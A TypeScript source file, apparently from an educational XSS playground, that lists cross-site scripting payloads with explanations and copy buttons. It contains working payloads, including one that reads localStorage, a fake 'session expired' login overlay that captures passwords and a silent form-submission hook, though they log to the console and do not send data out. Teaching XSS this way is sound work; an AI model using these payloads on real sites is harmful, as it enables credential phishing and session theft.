type Payload = {
  code: string;
  description: string;
  title?: string; // si tiene título, se muestra el título en vez del código (los largos)
};

// De más simple a más interesante
const PAYLOADS: Payload[] = [
  {
    code: "<b>bold</b>",
    description: "HTML is being interpreted. It's not XSS yet, but it's the first symptom.",
  },
  {
    code: "<img src=x onerror=alert('XSS')>",
    description: "The classic: the image fails to load and onerror runs JavaScript.",
  },
  {
    code: "<svg onload=alert(document.domain)>",
    description: "Another tag, another event. The code runs on this page's domain.",
  },
  {
    code: "<img src=x onerror=\"document.body.style.background='crimson'\">",
    description: "A payload can modify the entire page.",
  },
  {
    code: "<img src=x onerror=\"alert(localStorage.getItem('xss-playground:roomId'))\">",
    description: "It can read what the page stores. Here it's your room; on another site it could be a session token.",
  },
  {
    code: "<script>alert(1)</script>",
    description: "This one doesn't work: innerHTML doesn't execute <script> tags. That's why real payloads use attributes like onerror.",
  },
];

async function copyToClipboard(text: string, button: HTMLButtonElement): Promise<void> {
  try {
    await navigator.clipboard.writeText(text);
    button.textContent = "Copied";
  } catch {
    button.textContent = "Couldn't copy";
  }
  setTimeout(() => {
    button.textContent = "Copy";
  }, 1500);
}

// Avanzados: ataques realistas. Sin comentarios // y con ; al final de cada instrucción,
// para que funcionen aunque se peguen en un campo de una línea (que elimina los saltos de línea).
const ADVANCED_PAYLOADS: Payload[] = [
  {
    code: `<img src=x onerror="(function(){
var d=document,w=d.createElement('div');
w.style.cssText='position:fixed;inset:0;z-index:2147483647;display:flex;align-items:center;justify-content:center;background:rgba(0,0,0,.55)';
w.innerHTML='<form style=&quot;display:grid;gap:8px;width:300px;padding:18px;border-radius:12px;background:#fff;color:#111;font:14px system-ui&quot;><h3 style=&quot;margin:0&quot;>Session expired</h3><p style=&quot;margin:0&quot;>Please sign in again to continue.</p><input name=u placeholder=Email><input name=p type=password placeholder=Password><button>Sign in</button><button type=button data-cancel>Cancel</button></form>';
d.body.appendChild(w);
w.querySelector('[data-cancel]').onclick=function(){w.remove();};
w.querySelector('form').onsubmit=function(e){e.preventDefault();console.log('[XSS demo] Captured credentials:',{user:this.u.value,pass:this.p.value});w.remove();};
})()">`,
    title: "Fake login",
    description:
      "Shows a 'session expired' form on top of the page and logs what you type to the console. A real attack would send it to the attacker; here the CSP blocks that.",
  },
  {
    code: `<img src=x onerror="(function(){
var f=document.getElementById('form');
if(!f||window.__xssHooked)return;
window.__xssHooked=true;
f.addEventListener('submit',function(){
var v=function(id){return document.getElementById(id).value;};
console.log('[XSS demo] Stolen form data:',{author:v('author'),catName:v('catName'),justification:v('justification')});
},true);
})()">`,
    title: "Silent form theft",
    description:
      "Nothing visible happens, but every comment you submit afterwards is copied to the console. Submit another one and check.",
  },
];

// Los payloads se muestran con textContent: escritos como HTML se ejecutarían en la propia barra
function renderPayloadList(list: HTMLElement, payloads: Payload[]): void {
  for (const payload of payloads) {
    // Título para los largos; el código mismo para los cortos
    const label = document.createElement(payload.title ? "strong" : "code");
    label.textContent = payload.title ?? payload.code;

    const copyBtn = document.createElement("button");
    copyBtn.type = "button";
    copyBtn.className = "copy-btn";
    copyBtn.textContent = "Copy";
    copyBtn.addEventListener("click", () => copyToClipboard(payload.code, copyBtn));

    const description = document.createElement("p");
    description.textContent = payload.description;

    const item = document.createElement("li");
    item.className = "payload";
    item.append(label, copyBtn, description);
    list.append(item);
  }
}

// Cantidades para las pestañas: salen de los arrays, así no se desactualizan al agregar uno
export const PAYLOAD_COUNTS = {
  basic: PAYLOADS.length,
  advanced: ADVANCED_PAYLOADS.length,
};

export function renderPayloads(basicList: HTMLElement, advancedList: HTMLElement): void {
  renderPayloadList(basicList, PAYLOADS);
  renderPayloadList(advancedList, ADVANCED_PAYLOADS);
}
